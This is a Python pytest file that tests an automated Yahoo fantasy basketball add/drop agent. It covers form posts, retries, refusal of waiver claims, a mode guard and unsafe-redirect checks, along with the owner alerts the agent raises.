    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, result.problem) == (True, 1, None)
    [body] = yahoo.posts
    assert parse_qs(body) == {
        "stage": ["2"],
        "crumb": ["X"],
        "stat1": ["P"],
        "stat2": ["P"],
        "apid": [ADD],
        "dpid": [DROP],
    }
    assert yahoo.reads == [
        f"add 2902 {ADD}",
        f"team {BASE}/nba/2902/5?date=2026-12-03&stat1=K",
    ]
    assert [label for label, _ in result.pages] == ["add_page", "response", "team"]
    [(key, title, body)] = alerts
    assert key == f"roster:2902:{ADD}" and title == "Roster changed"
    assert "Jalen Williams" in body and "Damian Lillard" in body
    assert session._armed_add_drop is None and session._registered is None


def test_add_drop_rejected_twice_is_sent_twice_then_a_roster_alert():
    session = add_session()
    yahoo = FakeYahoo(session)  # the team page never changes
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (False, 2)
    assert len(yahoo.posts) == 2  # one retry, no third POST
    assert [r.split()[0] for r in yahoo.reads] == ["add", "team", "add", "team"]
    assert "did not keep" in result.problem
    [(key, title, _)] = alerts
    assert (key, title) == ("roster:2902", "Add/drop not saved")


def test_add_drop_kept_on_the_retry_is_saved():
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 2, 2)
    assert [k for k, _, _ in alerts] == [f"roster:2902:{ADD}"]


CLAIM_HTML = ADD_HTML.replace(">Add Free Agent<", ">Add Player via Waivers<")
# The heading is read inside the form: a free-agent header before the form must not
# vouch for a claim heading inside it, nor stand in for a missing one.
_FA_BEFORE_FORM = '<div id="add-drop-player-content"><h2 class="F-page-header">Add Free Agent</h2>'
FA_OUTSIDE_CLAIM_INSIDE = CLAIM_HTML.replace(
    '<div id="add-drop-player-content">', _FA_BEFORE_FORM, 1
)
FA_OUTSIDE_ONLY = ADD_HTML.replace('class="F-page-header"', 'class="other"').replace(
    '<div id="add-drop-player-content">', _FA_BEFORE_FORM, 1
)
DROP_BOX = f'<input type="checkbox" name="dpid" value="{DROP}" id="checkbox-{DROP}">'


@pytest.mark.parametrize(
    ("page", "why"),
    [
        (ADD_HTML.replace(DROP_BOX, DROP_BOX[:-1] + " disabled>"), "won't let Damian Lillard"),
        (ADD_HTML.replace(DROP_BOX, ""), "won't let Damian Lillard"),
        (
            ADD_HTML.replace(f'data-ys-playerid="{DROP}"', 'data-ys-playerid="99"').replace(
                DROP_BOX, DROP_BOX.replace(DROP, "99")
            ),
            "not offered",
        ),
        (ADD_HTML.replace('id="add-drop-players-form"', 'id="x"'), "could not read"),
        (ADD_HTML.replace("/nba/2902/5/addplayer", "/nba/2902/6/addplayer"), "not team 2902/5"),
        (ADD_HTML.replace('name="crumb"', 'name="bid"'), "unexpected fields"),
        (ADD_HTML.replace('value="10278"', f'value="{ADD}"', 1), "could not read"),
        # a waiver claim's page (synthetic edit of the sanitized add-page fixture): the
        # agent never claims, whatever the form would post
        (CLAIM_HTML, "not a free-agent add"),
        (FA_OUTSIDE_CLAIM_INSIDE, "not a free-agent add"),
        (FA_OUTSIDE_ONLY, "could not read the add page"),
    ],
    ids=[
        *("disabled", "no-box", "not-offered", "unreadable", "other-team", "odd-field"),
        *("odd-box", "waiver-claim", "fa-outside-claim-inside", "fa-outside-only"),
    ],
)
def test_add_drop_refused_on_the_add_page_sends_nothing(page, why):
    session = add_session()
    yahoo = FakeYahoo(session, add_pages=[page])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, yahoo.posts) == (False, 0, [])
    assert why in result.problem
    assert yahoo.reads == [f"add 2902 {ADD}"]  # no team read: nothing to check
    assert alerts == []


def test_add_form_problem_checks_the_add_and_the_roster():
    claim = parse_add_form(CLAIM_HTML)
    assert "not a free-agent add" in add_form_problem(
        claim, "2902", "5", AddDrop("2902", ADD, DROP)
    )
    form = parse_add_form(ADD_HTML)
    pair = AddDrop("2902", ADD, DROP)
    assert add_form_problem(form, "2902", "5", pair) is None
    assert "not 6703" in add_form_problem(form, "2902", "5", AddDrop("2902", "6703", DROP))
    on_roster = dataclasses.replace(
        form,
        drop_options=(*form.drop_options, dataclasses.replace(form.drop_options[0], yahoo_id=ADD)),
    )
    assert "already on the roster" in add_form_problem(on_roster, "2902", "5", pair)
    assert add_form_problem(form, "2902", "5", AddDrop("2902", ADD, None)) is None


@pytest.mark.parametrize("mode", ["off", "shadow"])
def test_add_drop_outside_live_mode_is_refused_by_the_guard(mode):
    blocks: list = []
    session = add_session(mode, blocks=blocks)
    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, yahoo.posts) == (False, 0, [])
    assert "guard refused" in result.problem
    assert yahoo.reads == [f"add 2902 {ADD}"]  # one try: nothing left, nothing to retry
    [(method, url, reason, alarming)] = blocks
    assert (method, url, alarming) == ("POST", ADD_POST_URL, True)  # a guard: alert
    assert "adds mode" in reason
    assert alerts == []
    assert session._armed_add_drop is None


def test_add_drop_form_that_would_send_something_else_is_not_sent():
    session = add_session()
    extra = [*_form_data(ADD_HTML, DROP), ["claim", "1"]]
    yahoo = FakeYahoo(session, outgoing=extra)
    result = submit(session)
    assert (result.posts, yahoo.posts) == (0, [])
    assert "does not match" in result.problem


def test_add_drop_form_the_page_refuses_to_tick_is_not_sent():
    session = add_session()
    yahoo = FakeYahoo(session, set_error=PlaywrightError("no enabled drop box"))
    result = submit(session)
    assert (result.posts, yahoo.posts) == (0, [])
    assert "no enabled drop box" in result.problem


def test_add_drop_post_that_failed_after_leaving_is_checked_on_the_team_page():
    session = add_session()
    yahoo = FakeYahoo(
        session, team_pages=[KEPT_HTML], load_error=FetchFailed("roto", "unsafe redirect")
    )
    result = submit(session)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 1, 1)
    assert [label for label, _ in result.pages] == ["add_page", "team"]


@pytest.mark.parametrize(
    "kwargs",
    [
        {"read_error": FetchFailed("roto", 503)},  # the re-read fails
        {"read_error": NeedsLogin("roto", "redirected to login")},
        {"load_error": PageBudgetExceeded("roto")},  # after the POST left
        {"load_error": NeedsLogin("roto", "redirected to login")},
        {"add_errors": {2: NeedsLogin("roto", "redirected to login")}},  # the retry's read
        {"add_errors": {2: PageBudgetExceeded("roto")}, "team_pages": [ROSTER_HTML]},
    ],
    ids=["reread-503", "reread-login", "post-budget", "post-login", "retry-login", "retry-budget"],
)
def test_add_drop_unconfirmed_on_any_error_once_a_post_left(kwargs):
    session = add_session()
    yahoo = FakeYahoo(session, **kwargs)
    alerts: list = []
    with pytest.raises(AddDropUnconfirmed) as info:
        submit(session, alerts=alerts)
    assert info.value.posts == len(yahoo.posts) == 1
    assert info.value.pair == AddDrop("2902", ADD, DROP)
    assert "not confirmed" in str(info.value)
    # every page read on the way goes with it, for the owner's record
    assert [label for label, _ in info.value.pages][:1] == ["add_page"]
    [(key, title, body)] = alerts
    assert (key, title) == ("roster:2902", "Add/drop not confirmed")
    assert "Check the roster" in body and "Damian Lillard" in body


@pytest.mark.parametrize("unsafe_on", [1, 2], ids=["first-post", "retry-post"])
def test_an_unsafe_redirect_on_the_add_drop_post_stops_and_is_named(unsafe_on):
    """From the verifier's repro (PR #36 pass 1): a POST whose response chain held a hop
    the guard never saw ("unsafe redirect") is never sent again, its reason stays the
    result's problem, and a guard: alert names it beside the roster: outcome."""
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML])
    real_load = yahoo._load

    def load(url, navigate):
        status, page = real_load(url, navigate)
        if len(yahoo.posts) == unsafe_on:
            raise FetchFailed("roto", "unsafe redirect")
        return status, page

    session._load = load
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (False, unsafe_on, unsafe_on)
    assert "unsafe redirect" in result.problem
    keys = [k for k, _, _ in alerts]
    assert keys == ["guard:roto", "roster:2902"]
    guard_body = alerts[0][2]
    assert "redirect" in guard_body and "not sent again" in guard_body
    assert "unsafe redirect" in alerts[1][2]


@pytest.mark.parametrize(
    ("method", "url"),
    [
        ("POST", "https://basketball.fantasysports.yahoo.com/nba/2902/5/addplayer"),
        ("GET", "https://basketball.fantasysports.yahoo.com/nba/2902/5/dropplayer?dpid=1"),
    ],
    ids=["re-posted", "denied-target"],
)
def test_a_redirect_hop_the_guard_would_refuse_is_the_unsafe_redirect(method, url):
    """The reason submit_add_drop stops on: a hop after the routed request that is not
    a read, or a read the guard denies."""
    first = SimpleNamespace(url=TEAM_URL, method="POST", redirected_from=None)
    response = SimpleNamespace(
        request=SimpleNamespace(url=url, method=method, redirected_from=first)
    )
    with pytest.raises(FetchFailed) as info:
        add_session()._check_redirects(response)
    assert info.value.status_or_reason == UNSAFE_REDIRECT


def test_an_unsafe_redirect_on_a_kept_add_drop_is_saved_and_still_named():
    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML], load_error=FetchFailed("roto", "unsafe redirect"))
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (True, 1)
    assert [k for k, _, _ in alerts] == ["guard:roto", f"roster:2902:{ADD}"]


def test_a_failing_alert_sink_never_hides_the_outcome():
    def broken(key, title, body):
        raise RuntimeError("store locked")

    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML])
    session.expect_add_drop("2902", ADD, DROP)
    assert session.submit_add_drop("2902", "5", DEC_3, alert=broken).saved
    session = add_session()
    FakeYahoo(session, read_error=FetchFailed("roto", 503))
    session.expect_add_drop("2902", ADD, DROP)
    with pytest.raises(AddDropUnconfirmed):
        session.submit_add_drop("2902", "5", DEC_3, alert=broken)


def test_add_drop_error_before_any_post_is_raised_as_it_is():
    session = add_session()
    yahoo = FakeYahoo(session, add_errors={1: NeedsLogin("roto", "redirected to login")})
    alerts: list = []
    with pytest.raises(NeedsLogin):
        submit(session, alerts=alerts)
    assert (yahoo.posts, alerts) == ([], [])


@pytest.mark.parametrize(
    "after",
    [
        ROSTER_HTML.replace(
            "</tbody>",
            f'<tr><td><a class="name" data-ys-playerid="{ADD}">J</a></td></tr></tbody>',
            1,
        ),  # added, but the drop is still there
        ROSTER_HTML.replace(f'data-ys-playerid="{DROP}"', 'data-ys-playerid="1"'),  # dropped only
    ],
    ids=["drop-still-there", "add-missing"],
)
def test_add_drop_holds_only_with_the_add_in_and_the_drop_out(after):
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[after])
    result = submit(session)
    assert (result.saved, result.posts, len(yahoo.posts)) == (False, 2, 2)


def test_add_without_a_drop_posts_no_dpid():
    session = add_session()
    added = ROSTER_HTML.replace(
        "</tbody>", f'<tr><td><a class="name" data-ys-playerid="{ADD}">J</a></td></tr></tbody>', 1
    )
    yahoo = FakeYahoo(session, team_pages=[added])
    result = submit(session, drop=None)
    assert result.saved
    [body] = yahoo.posts
    assert "dpid" not in parse_qs(body) and parse_qs(body)["apid"] == [ADD]


def test_submit_add_drop_needs_a_registration_for_that_league_and_an_own_team():
    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML])
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)
    session.expect_add_drop("2903", ADD, DROP)
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)
    session.expect_add_drop("2902", ADD, DROP)
    with pytest.raises(ValueError, match="not an own team"):
        session.submit_add_drop("2902", "6", DEC_3, alert=lambda *a: None)
    # Each registration is used up by one submit, whatever happened.
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)


@pytest.mark.parametrize(
    ("league", "add", "drop", "match"),
    [
        ("2902", "06702", DROP, "Yahoo ids"),
        ("2902", ADD, "", "Yahoo ids"),
        ("29a", ADD, DROP, "Yahoo ids"),
        ("2902", ADD, ADD, "both"),
    ],
)
def test_expect_add_drop_refuses_bad_ids(league, add, drop, match):
    with pytest.raises(ValueError, match=match):
        add_session().expect_add_drop(league, add, drop)


def test_expect_add_drop_refuses_the_h2h_account():
    with pytest.raises(ValueError, match="h2h account never adds"):
        add_session(account="h2h").expect_add_drop("2902", ADD, DROP)


# -- the add/drop save in a real Chrome --------------------------------------------

ADD_URL = f"{BASE}/nba/2902/addplayer?apid={ADD}"
VERIFY_URL = f"{BASE}/nba/2902/5?date=2026-12-03&stat1=K"


def open_add_session(stub, proxy, blocks=None, mode="live"):
    session = open_session(stub, proxy, blocks, account="roto", adds_mode=mode)
    session.set_own_teams(ROTO_OWN)
    return session


@pytest.mark.browser
def test_browser_add_drop_posts_the_registered_pair_and_checks_the_roster(home, proxy):
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): html("<p>done</p>"),
            VERIFY_URL: html(KEPT_HTML),
        }
    )
    blocks: list = []
    alerts: list = []
    with open_add_session(stub, proxy, blocks) as session:
        result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (True, 1)
    [(url, body, headers)] = stub.posts
    assert url == ADD_POST_URL
    assert headers["content-type"].startswith("application/x-www-form-urlencoded")
    assert parse_qs(body) == {
        "stage": ["2"],
        "crumb": ["X"],
        "stat1": ["P"],
        "stat2": ["P"],
        "apid": [ADD],
        "dpid": [DROP],
    }
    assert [s for s in stub.seen if "/nba/2902" in s] == [
        f"GET {ADD_URL}",
        f"POST {ADD_POST_URL}",
        f"GET {VERIFY_URL}",
    ]
    assert not any(b[0] == "POST" for b in blocks)
    assert [k for k, _, _ in alerts] == [f"roster:2902:{ADD}"]


@pytest.mark.browser
def test_browser_add_drop_rejected_twice_sends_two_posts(home, proxy):
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): html("<p>error</p>"),
            VERIFY_URL: html(ROSTER_HTML),
        }
    )
    alerts: list = []
    with open_add_session(stub, proxy) as session:
        result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(stub.posts)) == (False, 2, 2)
    assert [k for k, _, _ in alerts] == ["roster:2902"]


@pytest.mark.browser
def test_browser_add_drop_in_shadow_mode_never_leaves(home, proxy):
    stub = Stub({ADD_URL: html(ADD_HTML), ("POST", ADD_POST_URL): html("<p>done</p>")})
    blocks: list = []
    with open_add_session(stub, proxy, blocks, mode="shadow") as session:
        result = submit(session)
    assert (result.saved, result.posts, stub.posts) == (False, 0, [])
    assert "guard refused" in result.problem
    assert [b[:2] for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL)]


@pytest.mark.browser
def test_browser_add_drop_not_droppable_sends_nothing(home, proxy):
    page = ADD_HTML.replace(DROP_BOX, DROP_BOX[:-1] + " disabled>")
    stub = Stub({ADD_URL: html(page), ("POST", ADD_POST_URL): html("<p>done</p>")})
    with open_add_session(stub, proxy) as session:
        result = submit(session)
    assert (result.saved, result.posts, stub.posts) == (False, 0, [])
    assert "won't let" in result.problem
